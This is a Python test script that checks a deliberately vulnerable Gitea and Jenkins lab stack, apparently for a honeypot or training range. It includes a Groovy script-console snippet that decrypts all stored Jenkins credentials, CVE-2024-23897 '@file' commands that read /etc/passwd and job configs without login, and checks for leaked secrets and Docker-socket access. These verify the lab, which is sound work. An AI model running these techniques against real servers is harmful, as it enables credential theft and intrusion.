#!/usr/bin/env python3
"""Checks against the running test stack. Driven by tests/run.sh through environment variables."""
import base64
import json
import os
import pathlib
import re
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.parse
import urllib.request
from http import cookiejar

E = os.environ
GITEA, JENKINS = E["GITEA_URL"], E["JENKINS_URL"]
CONTENT, STATE = pathlib.Path(E["CONTENT_DIR"]), pathlib.Path(E["STATE_DIR"])
AFTER_RESTART = "--after-restart" in sys.argv
RESULTS = []


def check(name, ok, detail=""):
    RESULTS.append(bool(ok))
    print("%s  %s%s" % ("PASS" if ok else "FAIL", name, (" -- " + str(detail)) if detail else ""), flush=True)
    return ok


def http(url, method="GET", data=None, headers=None, auth=None, opener=None):
    headers = dict(headers or {})
    if auth:
        headers["Authorization"] = "Basic " + base64.b64encode(("%s:%s" % auth).encode()).decode()
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        resp = (opener.open(req, timeout=60) if opener else urllib.request.urlopen(req, timeout=60))
        return resp.status, resp.read(), resp.headers
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read(), exc.headers


def jget(url, **kw):
    status, body, _ = http(url, **kw)
    try:
        return status, json.loads(body.decode("utf-8"))
    except ValueError:
        return status, None


def git_env(home):
    env = {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}
    env.update({"HOME": home, "GIT_CONFIG_NOSYSTEM": "1", "GIT_CONFIG_GLOBAL": os.devnull, "GIT_TERMINAL_PROMPT": "0"})
    return env


def run(cmd, env=None, cwd=None):
    res = subprocess.run(cmd, env=env, cwd=cwd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    return res.returncode, res.stdout.decode("utf-8", "replace")


def main():
    users_doc = json.loads((CONTENT / "users.json").read_text())
    users, org = users_doc["users"], users_doc["org"]
    index = json.loads((CONTENT / "repos" / "index.json").read_text())
    secrets = json.loads((CONTENT / "secrets.json").read_text())
    token = (STATE / "gitea-token").read_text().strip()
    metas = {}
    for entry in index:
        meta = json.loads((CONTENT / entry["dir"] / "repo.json").read_text())
        metas["%s/%s" % (meta["owner"], meta["name"])] = meta
    limited = [u["username"] for u in users if u.get("visibility") == "limited"]
    hidden = {full for full, m in metas.items() if m["private"] or m["owner"] in limited}
    public = sorted(set(metas) - hidden)

    # ------------------------------------------------------------------ Gitea
    print("--- Gitea")
    status, ver = jget(GITEA + "/api/v1/version")
    check("gitea answers, pinned version", status == 200 and ver.get("version") == "1.19.4", ver)
    status, found = jget(GITEA + "/api/v1/repos/search?limit=50")
    anon = sorted(r["full_name"] for r in (found or {}).get("data", []))
    check("anonymous visitor sees exactly the public repositories", anon == public, "%d of %d total" % (len(anon), len(metas)))
    status, found = jget(GITEA + "/api/v1/repos/search?limit=50", headers={"Authorization": "token " + token})
    everything = sorted(r["full_name"] for r in (found or {}).get("data", []))
    check("repository count matches the generated content", everything == sorted(metas), "%d repositories" % len(everything))
    status, found = jget(GITEA + "/api/v1/users/search?limit=50")
    listed = sorted(u["login"] for u in (found or {}).get("data", []) if u["login"] != "bwtest-visitor")
    expect = sorted([u["username"] for u in users if u["username"] not in limited] + [E["GITEA_ADMIN_USER"]])
    check("anonymous visitor can list the users", listed == expect, ", ".join(listed))
    status, _, _ = http(GITEA + "/explore/users")
    check("anonymous visitor can open the user and repository explorer", status == 200 and http(GITEA + "/explore/repos")[0] == 200)
    status, o = jget(GITEA + "/api/v1/orgs/" + org["name"])
    check("organisation '%s' exists and is public" % org["name"], status == 200 and o.get("visibility") == "public")
    status, body, _ = http(GITEA + "/user/install")
    check("no install wizard", status in (302, 303, 404) or b"Initial Configuration" not in body, status)

    with tempfile.TemporaryDirectory() as tmp:
        env = git_env(tmp)
        totals = {}
        for full, meta in sorted(metas.items()):
            dest = os.path.join(tmp, full.replace("/", "__"))
            url = "%s/%s.git" % (GITEA, full)
            if full in hidden:
                rc, out = run(["git", "clone", "-q", url, dest + "-anon"], env=env)
                check("%s: anonymous clone is refused" % full, rc != 0)
                scheme, rest = url.split("://", 1)
                url = "%s://%s:%s@%s" % (scheme, E["GITEA_ADMIN_USER"], token, rest)
            rc, out = run(["git", "clone", "-q", url, dest], env=env)
            if not check("%s: %s clone works" % (full, "authenticated" if full in hidden else "anonymous"), rc == 0, out.strip()[-200:]):
                continue
            rc, count = run(["git", "rev-list", "--count", "HEAD"], env=env, cwd=dest)
            totals[full] = int(count.strip() or 0)
            check("%s: %d commits, as generated" % (full, meta["commit_count"]), totals[full] == meta["commit_count"], count.strip())
            commits = json.loads((CONTENT / "repos" / meta["owner"] / meta["name"] / "commits.json").read_text())
            rc, out = run(["git", "log", "--reverse", "--format=%an|%ae|%aI|%cI|%s"], env=env, cwd=dest)
            got = out.strip().split("\n")
            want = ["%s|%s|%s|%s|%s" % (c["author"]["name"], c["author"]["email"], c["date"], c["date"], c["message"].split("\n")[0])
                    for c in commits]
            check("%s: authors, dates and messages match" % full, got == want,
                  "" if got == want else "first difference: %r" % next((g for g, w in zip(got, want) if g != w), None))
            rc, tags = run(["git", "tag"], env=env, cwd=dest)
            check("%s: tags match" % full, sorted(tags.split()) == sorted(meta.get("tags", [])))
            rc, patch = run(["git", "log", "-p", "--all"], env=env, cwd=dest)
            rc, head_files = run(["git", "grep", "-I", "-l", "-e", "", "HEAD"], env=env, cwd=dest)
            for s in [s for s in secrets["repositories"] if s["repo"] == full]:
                value = s["value"].strip().split("\n")[0]
                in_history = value in patch
                rc, hits = run(["git", "grep", "-F", "-l", "-e", value, "HEAD", "--", s["path"]], env=env, cwd=dest)
                in_head = rc == 0
                label = "%s: %s (%s) in history%s" % (full, s["kind"], s["path"], "" if s["in_head"] else ", gone from HEAD")
                check(label, in_history and in_head == s["in_head"], "history=%s head=%s" % (in_history, in_head))
        rc, out = run(["git", "ls-remote", "ssh://git@127.0.0.1:18222/%s/customer-portal.git" % org["name"]],
                      env=dict(env, GIT_SSH_COMMAND="ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null"))
        check("git over SSH port answers (key authentication required)", "Permission denied" in out or rc == 0,
              next((ln.strip() for ln in out.split("\n") if "Permission denied" in ln), "listing returned")[:90])

    for u in users:
        status, me = jget(GITEA + "/api/v1/user", auth=(u["username"], u["password"]))
        check("IT user %s logs in to the Gitea API with the generated password" % u["username"],
              status == 200 and me.get("login") == u["username"] and me.get("email") == u["email"], status)
    private = [full for full, m in metas.items() if m["private"]]
    member = users[0]
    for full in private:
        status, _ = jget(GITEA + "/api/v1/repos/" + full, auth=(member["username"], member["password"]))
        check("%s: readable by organisation member %s" % (full, member["username"]), status == 200, status)

    if not AFTER_RESTART:
        jar = cookiejar.CookieJar()
        opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
        status, page, _ = http(GITEA + "/user/sign_up", opener=opener)
        m = re.search(rb'name="_csrf"\s+value="([^"]+)"', page)
        has_captcha = b"captcha" in page.lower()
        form = urllib.parse.urlencode({"_csrf": m.group(1).decode() if m else "", "user_name": "bwtest-visitor",
                                       "email": "bwtest-visitor@example.org", "password": "Visitor-Test-99", "retype": "Visitor-Test-99"}).encode()
        http(GITEA + "/user/sign_up", method="POST", data=form, opener=opener,
             headers={"Content-Type": "application/x-www-form-urlencoded"})
        status, me = jget(GITEA + "/api/v1/user", auth=("bwtest-visitor", "Visitor-Test-99"))
        check("open self-registration works, no CAPTCHA, no e-mail confirmation", status == 200 and not has_captcha, status)
        for name in limited:
            for full in [f for f in metas if f.startswith(name + "/")]:
                a, _ = jget(GITEA + "/api/v1/repos/" + full)
                b, _ = jget(GITEA + "/api/v1/repos/" + full, auth=("bwtest-visitor", "Visitor-Test-99"))
                check("%s: hidden from anonymous, visible to any self-registered account" % full, a == 404 and b == 200, "%s/%s" % (a, b))
        for full in private:
            b, _ = jget(GITEA + "/api/v1/repos/" + full, auth=("bwtest-visitor", "Visitor-Test-99"))
            check("%s: not visible to a self-registered account" % full, b == 404, b)

    rc, out = run(["docker", "exec", "-u", "git", E["GITEA_CONTAINER"], "sqlite3", "/data/gitea/gitea.db",
                   "select count(*) from user where type=0 and created_unix > strftime('%s','now','-2 days') and lower_name <> 'bwtest-visitor'"])
    check("accounts are back-dated (none look created today)", out.strip() == "0", out.strip())
    for name in ("gitea.log", "access.log", "router.log"):
        f = pathlib.Path(E["GITEA_LOGS"]) / name
        check("gitea log file %s is written on the host" % name, f.is_file() and f.stat().st_size > 0)
    http(GITEA + "/explore/repos?q=bwtest-forwarded", headers={"X-Forwarded-For": "203.0.113.77"})
    line = ""
    for _ in range(10):
        access = (pathlib.Path(E["GITEA_LOGS"]) / "access.log").read_text(errors="replace")
        line = next((ln for ln in access.split("\n") if "q=bwtest-forwarded" in ln), "")
        if line:
            break
        time.sleep(1)
    check("gitea access log shows the visitor address passed on by the proxy", line.startswith("203.0.113.77"), line[:70])

    # ------------------------------------------------------------------ Jenkins
    print("--- Jenkins")
    jobs_dir = CONTENT / "jenkins" / "jobs"
    want_jobs = sorted(p.name for p in jobs_dir.iterdir() if p.is_dir())
    status, _, hdrs = http(JENKINS + "/login")
    check("jenkins answers, pinned version", status == 200 and hdrs.get("X-Jenkins") == "2.426.2", hdrs.get("X-Jenkins"))
    status, root = jget(JENKINS + "/api/json?tree=jobs[name,color,buildable]")
    names = sorted(j["name"] for j in (root or {}).get("jobs", []))
    check("anonymous visitor can list the jobs", status == 200 and names == want_jobs, ", ".join(names))
    disabled = [j["name"] for j in (root or {}).get("jobs", []) if not j.get("buildable")]
    check("one legacy job is disabled", len(disabled) == 1, disabled)
    status, _, _ = http(JENKINS + "/script")
    check("script console is not open to anonymous", status == 403, status)
    status, page, _ = http(JENKINS + "/")
    check("no setup wizard, the dashboard is shown to anonymous visitors",
          status == 200 and b"Unlock Jenkins" not in page and b"portal-build-deploy" in page, status)

    total_builds = 0
    for job in want_jobs:
        recorded = json.loads((jobs_dir / job / "builds.json").read_text())["builds"]
        status, data = jget(JENKINS + "/job/%s/api/json?tree=builds[number,result,timestamp,builtOn]" % job)
        got = sorted((b["number"], b["result"], b["timestamp"]) for b in (data or {}).get("builds", []))
        want = sorted((b["number"], b["result"], b["timestamp_ms"]) for b in recorded)
        total_builds += len(got)
        check("%s: %d recorded builds are shown" % (job, len(want)), got == want, "%d shown" % len(got))
    for s in secrets["jenkins"]:
        if s["where"] != "console log":
            continue
        recorded = json.loads((jobs_dir / s["job"] / "builds.json").read_text())["builds"]
        number = recorded[-1]["number"]
        value = token if s["value"] == "@@GITEA_TOKEN@@" else s["value"]
        status, body, _ = http(JENKINS + "/job/%s/%d/consoleText" % (s["job"], number))
        check("%s #%d: console log leaks %s to an anonymous reader" % (s["job"], number, s["kind"]),
              status == 200 and value in body.decode("utf-8", "replace"), status)
    status, body, _ = http(JENKINS + "/job/portal-build-deploy/lastBuild/consoleText")
    check("no unresolved placeholders in build logs", b"@@" not in body and re.search(rb"Checking out Revision [0-9a-f]{40} ", body) is not None)

    jar = cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    admin = (E["JENKINS_ADMIN_USER"], E["JENKINS_ADMIN_PASSWORD"])
    status, crumb = jget(JENKINS + "/crumbIssuer/api/json", auth=admin, opener=opener)
    check("admin logs in with the weak password", status == 200 and admin[1] == "jenkins", status)

    def groovy(script):
        st, body, _ = http(JENKINS + "/scriptText", method="POST", data=urllib.parse.urlencode({"script": script}).encode(),
                           auth=admin, opener=opener, headers={crumb["crumbRequestField"]: crumb["crumb"],
                                                              "Content-Type": "application/x-www-form-urlencoded"})
        return st, body.decode("utf-8", "replace")

    status, out = groovy("println(['id', '-un'].execute().text.trim() + ' ' + (6 * 7))")
    check("admin runs Groovy (and OS commands) through the script console", status == 200 and out.strip() == "jenkins 42", out.strip()[:80])
    dump = """
import com.cloudbees.plugins.credentials.SystemCredentialsProvider
import groovy.json.JsonOutput
def out = [:]
SystemCredentialsProvider.getInstance().getCredentials().each { c ->
  def v = null
  if (c.hasProperty('password')) v = c.password?.plainText
  else if (c.hasProperty('secret')) v = c.secret?.plainText
  else if (c.hasProperty('privateKeys')) v = c.privateKeys[0]
  else if (c.hasProperty('content')) v = c.content.text
  out[c.id] = [type: c.class.simpleName, username: c.hasProperty('username') ? c.username : null, value: v]
}
println JsonOutput.toJson(out)
"""
    status, out = groovy(dump)
    try:
        stored = json.loads(out)
    except ValueError:
        stored = {}
    boot = json.loads((CONTENT / "jenkins" / "bootstrap.json").read_text())
    key_file = STATE / "deploy_key"
    deploy_key = key_file.read_text() if key_file.exists() else None
    check("credential store holds %d entries" % len(boot["credentials"]), sorted(stored) == sorted(c["id"] for c in boot["credentials"]),
          ", ".join(sorted(stored)))
    for c in boot["credentials"]:
        want = c.get("password") or c.get("secret") or c.get("private_key") or c.get("content")
        want = {"@@GITEA_TOKEN@@": token, "@@DEPLOY_SSH_PRIVATE_KEY@@": deploy_key}.get(want, want)
        have = (stored.get(c["id"]) or {}).get("value")
        ok = have is not None and (want is None or have.strip() == want.strip())
        check("credential %s (%s) decrypts to the expected value" % (c["id"], c["type"]), ok)
    status, out = groovy("println(jenkins.model.Jenkins.get().getNodes().collect { it.nodeName + ':' + (it.toComputer()?.isOffline()) })")
    check("build agent is defined and offline (jobs cannot run by themselves)", out.strip() == "[dev01-host:true]", out.strip())
    status, out = groovy("println(hudson.model.User.getAll().collect { it.id }.sort())")
    expected_users = sorted([admin[0]] + [u["id"] for u in boot["users"]])
    check("Jenkins accounts for IT staff exist", out.strip() == str(expected_users).replace("'", ""), out.strip())
    check("bootstrap file was removed after import", not (pathlib.Path(E["JENKINS_DATA"]) / "bootstrap" / "bootstrap.json").exists())
    status, out = groovy("println(jenkins.model.Jenkins.get().pluginManager.plugins.findAll { !it.isActive() || it.hasCycleDependency() }.collect { it.shortName })")
    check("all pinned plugins load on this controller version", out.strip() == "[]", out.strip())
    status, out = groovy("println(jenkins.model.Jenkins.get().pluginManager.getFailedPlugins().collect { it.name })")
    check("no failed plugins", out.strip() == "[]", out.strip())

    # CVE-2024-23897: the CLI expands @file arguments on the controller, anonymous read is enough.
    cli = ("cd /tmp && curl -fsS -o jenkins-cli.jar http://127.0.0.1:8080/jnlpJars/jenkins-cli.jar && "
           "java -jar jenkins-cli.jar -s http://127.0.0.1:8080 -http %s 2>&1")
    rc, out = run(["docker", "exec", E["JENKINS_CONTAINER"], "sh", "-c", cli % "who-am-i @/etc/passwd"])
    check("CVE-2024-23897: who-am-i @/etc/passwd echoes the first line", "root:x:0:0" in out, out.strip().split("\n")[0][:90])
    rc, out = run(["docker", "exec", E["JENKINS_CONTAINER"], "sh", "-c", cli % "connect-node @/etc/passwd"])
    check("CVE-2024-23897: connect-node @file returns the whole file without login",
          "jenkins:x:1000" in out and "root:x:0:0" in out, "%d lines" % len(out.strip().split("\n")))
    svc_backup = next(c["password"] for c in boot["credentials"] if c["id"] == "svc-backup")
    rc, out = run(["docker", "exec", E["JENKINS_CONTAINER"], "sh", "-c",
                   cli % "connect-node @/var/jenkins_home/jobs/nightly-db-backup/config.xml"])
    check("CVE-2024-23897: job config with the inline service account password is readable", svc_backup in out)
    rc, out = run(["docker", "exec", E["JENKINS_CONTAINER"], "sh", "-c",
                   "curl -s --unix-socket /var/run/docker.sock http://localhost/version"])
    check("Docker socket of the host is usable from inside the Jenkins container", '"ApiVersion"' in out, out.strip()[:60])
    rc, out = run(["docker", "inspect", "-f", "{{.HostConfig.RestartPolicy.Name}}", E["GITEA_CONTAINER"], E["JENKINS_CONTAINER"]])
    check("both containers restart by themselves", out.split() == ["unless-stopped", "unless-stopped"], out.split())

    logs = pathlib.Path(E["JENKINS_LOGS"])
    check("jenkins log file is written on the host", (logs / "jenkins.log").is_file() and (logs / "jenkins.log").stat().st_size > 0)
    access = (logs / "access.log").read_text(errors="replace") if (logs / "access.log").is_file() else ""
    check("jenkins access log records requests", "POST /scriptText" in access and "POST /cli " in access)
    audit = "".join(p.read_text(errors="replace") for p in sorted(logs.glob("audit.log*")) if not p.name.endswith(".lck"))
    check("jenkins audit trail records script console use with the user name", re.search(r"/scriptText by %s" % admin[0], audit) is not None,
          audit.strip().split("\n")[-1][:100] if audit else "empty")

    failed = RESULTS.count(False)
    print("\n%d checks, %d failed%s" % (len(RESULTS), failed, " (after restart)" if AFTER_RESTART else ""))
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
